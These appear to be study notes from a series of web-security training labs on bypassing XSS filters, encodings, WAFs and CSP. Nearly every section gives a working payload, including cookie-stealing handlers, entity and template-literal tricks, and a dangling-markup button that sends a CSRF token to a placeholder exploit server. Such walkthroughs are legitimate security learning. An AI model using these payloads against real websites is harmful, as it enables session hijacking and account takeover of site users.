# XSS contexts — filter and encoding bypasses

Eleven labs, each defeating a specific, different filter/encoding scheme. The general approach for all of them: **probe the filter character-by-character in Burp Repeater first**, then pick the technique that fits the actual gap found — never assume a previous lab's bypass carries over.

## Attribute context, angle brackets HTML-encoded

No new tags possible — but the input lands inside an existing attribute value. Break out with the quote character the template *actually* uses, and add a new attribute (event handler) onto the same tag:

```
" onmouseover="alert(1)
```

No angle brackets needed at all.

## Fully attacker-controlled attribute value (no breakout needed)

When an entire `href` comes from a form field with no surrounding fixed text, you don't need to escape or break out of anything — just submit the full payload as the field's whole value:

```
javascript:alert(document.cookie)
```

**Common mistake:** writing out the whole `<a href="...">...</a>` tag into the field. Only the attribute *value* goes in — the page already builds the wrapping element.

## JavaScript string-literal sink

Input lands inside `var x = 'INPUT';` in an actual `<script>` block — no tags or attributes involved.

```
';alert(document.cookie)//
```

Close the open string, write a real statement, comment out the remainder of the line. **Common mistake:** retyping the whole surrounding declaration instead of supplying only the piece that fills the gap.

## JS string, quote and backslash both escaped

Sending `'` comes back `\'`; sending `\'` (trying to cancel the filter's escaping) comes back `\\\'` — confirms a naive per-character filter, not sequence-aware. Neither direct breakout nor backslash-cancelling works here. But angle brackets are untouched, and the HTML parser looks for a literal `</script>` as plain text *before* the JS parser ever runs:

```
</script><script>alert(1)</script>
```

## JS string, only the quote escaped (backslash untouched)

A different, exploitable variant: send a **leading backslash before your quote** (`\'`). The filter's own escaping turns your `'` into `\'`, combining with your leading backslash into `\\'` in the output — a complete `\\` escape sequence (one literal backslash) followed by a real, unescaped quote:

```
\'-alert(1)//
```

Confirm with a bare `\'` Repeater test first — look for `\\'` in the raw response — before building the real payload.

## `onclick` event-handler attribute, everything escaped

Angle brackets, double quotes HTML-encoded; single quote *and* backslash both escaped — closing off every previous trick at once. The actual injection point also turned out to be a **different field** than the one implied by the lab description (Website, not Name).

Bypass: submit the HTML *entity* `&apos;` instead of a real quote. The filter only ever escapes literal `'` bytes — your input never contains one, so nothing gets escaped. The browser decodes `&apos;` back into a real `'` only when parsing the HTML attribute, by which point server-side escaping has already finished.

```
http://foo?&apos;-alert(1)-&apos;
```

Decodes to `'http://foo?' - alert(1) - ''` inside `track(...)` — read as a subtraction expression, calling `alert(1)` as a side effect with no semicolon or comment needed.

## JS template literal, everything Unicode-escaped

Angle brackets, both quotes, backslash, *and* the backtick itself all escaped. None of it matters — template literals support `${...}` substitution that evaluates as live code without ever breaking out of the surrounding backtick string:

```
${alert(1)}
```

## WAF blocking most tags and attributes

Don't guess whole payloads — **probe one bare tag at a time**, then one attribute at a time:

- `<script>`, `<img>`, `<svg>` → blocked
- `<body>` → passes; `onresize` on it → passes

Since the lab needs zero interaction and `onresize` only fires on an actual resize, delivery needs the exploit server with a forced resize:

```html
<iframe src="https://TARGET/?search=%3Cbody%20onresize%3Dprint()%3E"
        onload="this.style.width='100px'"></iframe>
```

## All standard tags blocked, custom tags allowed

A made-up tag (`<xss>`) has no built-in behavior, so it still needs an event handler — and it still has to fire automatically:

```
<xss id=x onfocus=alert(document.cookie) tabindex=1>
```

`tabindex` makes an otherwise non-focusable custom element focusable; combined with the page's own auto-focus-on-load behavior and `onfocus`, no click is needed.

## Some SVG markup allowed

Burp Intruder (Sniper) batch-testing SVG sub-tag variants from PortSwigger's own XSS cheat sheet found the one that slips past the WAF:

```
<svg><animatetransform onbegin=alert(1) attributeName=transform>
```

(`animate`, `animatemotion`, `set` were all blocked; `animatetransform` wasn't.) A WAF's blocklist is rarely "all variants of X" — it's usually a handful of specific strings, so batch-test variants rather than guessing one at a time.

## Reflected XSS in a canonical `<link>` tag

The home page reflects its own **raw, still-percent-encoded** query string into a self-referencing `<link rel="canonical" href='...'>` — with only angle brackets escaped, and the href wrapped in **single** quotes (not double). The entire raw query string is reflected, so no parameter name prefix at all:

```
?%27accesskey=%27x%27onclick=%27alert(1)
```

Trigger (`accesskey` + `onclick`) is **Chrome-only** — requires switching browsers for the PoC step.

## Reflected XSS protected by very strict CSP — dangling markup

CSP: `default-src 'self'; script-src 'self'; ...` — deliberately missing `form-action`. The `email` field on `/my-account` reflects into an input's `value="..."` attribute; breaking out injects a brand-new submit button tied to the *same* form (which already carries the real CSRF token):

```
blah@blah"><button formaction="https://EXPLOIT-SERVER" formmethod="get">Click me</button>
```

`formmethod="get"` makes the stolen CSRF token travel as a URL query parameter, readable off the exploit server. Since `form-action` governs form submissions and isn't restricted by the rest of the policy, CSP never blocks this — it's just an ordinary (dangling) form submission.

**General CSP lesson:** CSP blocks *new* script-execution contexts and cross-origin resource loads — it does **not** restrict directives it was never told about. `form-action` is easy to overlook since it looks like "just forms," not an attack surface.
